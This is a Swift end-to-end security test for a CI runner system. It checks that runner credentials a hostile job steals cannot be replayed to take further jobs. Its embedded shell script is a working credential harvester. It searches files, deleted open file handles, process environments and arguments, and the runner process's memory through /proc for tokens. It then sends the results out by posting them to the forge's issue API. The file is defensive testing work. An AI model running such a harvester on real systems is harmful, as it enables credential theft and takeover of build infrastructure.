import E2ESupport
import Foundation
import Testing

extension Infra {
    /// A hostile job takes what it can reach as root in its container (files, deleted files still open, every
    /// process's arguments, environment and memory) and hands it to a second client, which asks the server for a job
    /// with it: while the job runs, after it ends, and after kinhin has stopped and deleted the instance.
    @Suite("One job per runner: replayed credential", .tags(.security), .enabled(if: OneJob.runtime.isAvailable))
    struct OneJobReplayTests {
        /// What the job collects: credentials in the forms the runner sends or stores them, and every long token-like
        /// run, so the registration token would be found however it is held.
        private static let harvest = #"""
            set +e
            PAT='x-runner-(token|uuid): [A-Za-z0-9-]+|"(uuid|token)": *"[A-Za-z0-9-]+"|[A-Za-z0-9]{40,}|[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}'
            OUT=$(mktemp -d)
            grep -rahoiIE "$PAT" /opt/gitea-runner /root /tmp /var /run /etc /home 2>/dev/null | sort -u > "$OUT/files"
            for fd in /proc/[0-9]*/fd/*; do
              case "$(readlink "$fd" 2>/dev/null)" in
                *"(deleted)"*) head -c 1000000 "$fd" 2>/dev/null | grep -aoiE "$PAT" ;;
              esac
            done | sort -u > "$OUT/deleted"
            cat /proc/[0-9]*/environ /proc/[0-9]*/cmdline 2>/dev/null | tr '\0' '\n' | grep -aoiE "$PAT" | sort -u > "$OUT/procs"
            : > "$OUT/memory"
            STATS=
            for p in /proc/[0-9]*; do
              [ "${p#/proc/}" = "$$" ] && continue
              cmd=$(tr '\0' ' ' < "$p/cmdline" 2>/dev/null)
              case "$cmd" in *gitea-runner*) ;; *) continue ;; esac
              while read -r range perms _ _ _ name; do
                case "$perms" in r*) ;; *) continue ;; esac
                case "$name" in "[v"*) continue ;; esac
                start=$((16#${range%-*}))
                size=$((16#${range#*-} - start))
                [ "$size" -le 268435456 ] || continue
                dd if="$p/mem" bs=1M iflag=skip_bytes,count_bytes skip="$start" count="$size" status=none 2>/dev/null
              done < "$p/maps" | grep -aoiE "$PAT" | sort -u > "$OUT/one"
              STATS="$STATS pid=${p#/proc/}:$(wc -l < "$OUT/one")"
              cat "$OUT/one" >> "$OUT/memory"
            done
            {
              for f in files deleted procs memory; do echo "## $f"; head -c 1500000 "$OUT/$f"; echo; done
              echo "## stats runnerfile=$(find / -xdev -name .runner 2>/dev/null | wc -l) capeff=$(grep CapEff /proc/self/status | tr -d '[:space:]')$STATS"
            } > "$OUT/loot"
            { printf '{"title":"proof-loot-%s","body":"' "$E2E_NONCE"; base64 -w0 "$OUT/loot"; printf '"}'; } > "$OUT/post"
            curl -sf -o /dev/null -X POST "$E2E_API/issues" -H "Authorization: token $E2E_TOKEN" \
              -H "Content-Type: application/json" --data-binary @"$OUT/post" || exit 1
            rm -rf "$OUT"
            for _ in $(seq 1 200); do
              curl -s "$E2E_API/issues?state=all&type=issues&limit=50" -H "Authorization: token $E2E_TOKEN" \
                | grep -q "proof-go-$E2E_NONCE" && break
              sleep 3
            done
            set -e
            """#

        private struct Credential: Hashable {
            let uuid: String
            let token: String
        }

        @Test("a replayed runner credential takes no job", arguments: OneJobServer.all.filter(\.enforced))
        func replay(server: OneJobServer) async throws {
            var options = Lane.Options()
            options.forgeImage = server.image
            options.maxRunners = 1
            options.extraConfig = "healing:\n  auto: none"
            try await Lane.with(forge: server.forge, runtime: OneJob.runtime, options: options) { lane in
                let fixture = try #require(lane.fixture as? GiteaFixture)
                let labels = fixture.jobLabels(for: OneJob.runtime)
                let thief = E2E.randomID() + E2E.randomID()
                let victim = E2E.randomID() + E2E.randomID()
                try await fixture.pushJobs(
                    name: "replay", labels: labels,
                    jobs: [
                        (id: "thief", nonce: thief, script: fixture.proofScript(extra: Self.harvest)),
                        (id: "victim", nonce: victim, script: fixture.proofScript(extra: "")),
                    ])

                let posted = try await fixture.awaitProof(nonce: "loot-\(thief)", timeout: 600)
                let data = try #require(Data(base64Encoded: posted.trimmingCharacters(in: .whitespacesAndNewlines)))
                let loot = String(decoding: data, as: UTF8.self)
                print("[\(server.image)] \(loot.split(separator: "\n").last { $0.hasPrefix("## stats") } ?? "")")

                let registration = try await fixture.registrationToken()
                let leaked = loot.contains(registration)
                print("[\(server.image)] registration token readable by the job: \(leaked)")
                #expect(!leaked, "the job can read the registration token and register its own runners")

                // While the job runs, with the second job queued.
                var live: [Credential] = []
                var stolen = false
                for credential in Self.credentials(in: loot) {
                    let answer = try await fixture.fetchTask(uuid: credential.uuid, token: credential.token)
                    guard answer.status == 200 else { continue }
                    live.append(credential)
                    if answer.task { stolen = true }
                }
                print("[\(server.image)] during the job: \(live.count) working credential(s), took a job: \(stolen)")
                #expect(!live.isEmpty, "the harvest found no working credential, so the replay proves nothing")
                #expect(!stolen, "a second client took a job with the running job's credential")

                try await fixture.openIssue(title: "proof-go-\(thief)")
                let report = try await fixture.awaitProof(nonce: thief, timeout: 600)
                let instance = report.split(separator: " ").map(String.init)[1]
                _ = try await eventually("the thief's instance to be deleted", timeout: 300, interval: 5) {
                    await Instances.running(OneJob.runtime, image: lane.image).contains(instance) ? nil : true
                }
                _ = try await fixture.awaitProof(nonce: victim, timeout: 600)

                // kinhin gone and every instance with it: what the job copied out is all that is left.
                await lane.daemon?.stop()
                await Instances.removeAll(OneJob.runtime, image: lane.image)
                let late = E2E.randomID() + E2E.randomID()
                try await fixture.pushJobs(
                    name: "late", labels: labels,
                    jobs: [(id: "late", nonce: late, script: fixture.proofScript(extra: ""))])
                try await Task.sleep(for: .seconds(10))
                for credential in live {
                    let answer = try await fixture.fetchTask(uuid: credential.uuid, token: credential.token)
                    print("[\(server.image)] after the job: \(answer.status) task=\(answer.task) \(answer.text)")
                    #expect(!answer.task, "the credential took a job after its own job ended")
                    #expect(answer.status != 200, "the server still accepts the credential after its job")
                }
            }
        }

        /// The pairs worth trying: what the runner's own headers and registration file hold.
        private static func credentials(in loot: String) -> [Credential] {
            func matches(_ pattern: String) -> [String] {
                guard let regex = try? NSRegularExpression(pattern: pattern, options: [.caseInsensitive]) else {
                    return []
                }
                let text = loot as NSString
                return regex.matches(in: loot, range: NSRange(location: 0, length: text.length))
                    .map { text.substring(with: $0.range(at: 1)) }
            }
            let uuid = #"([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})"#
            let uuids = Set(matches("x-runner-uuid: " + uuid) + matches(#""uuid": *""# + uuid + "\""))
            var tokens = Set(
                matches("x-runner-token: ([0-9a-f]{40})") + matches(#""token": *"([0-9a-f]{40})""#))
            if tokens.isEmpty { tokens = Set(matches(#"(?m)^([0-9a-f]{40})$"#).prefix(100)) }
            return uuids.flatMap { uuid in tokens.map { Credential(uuid: uuid, token: $0) } }
        }
    }
}
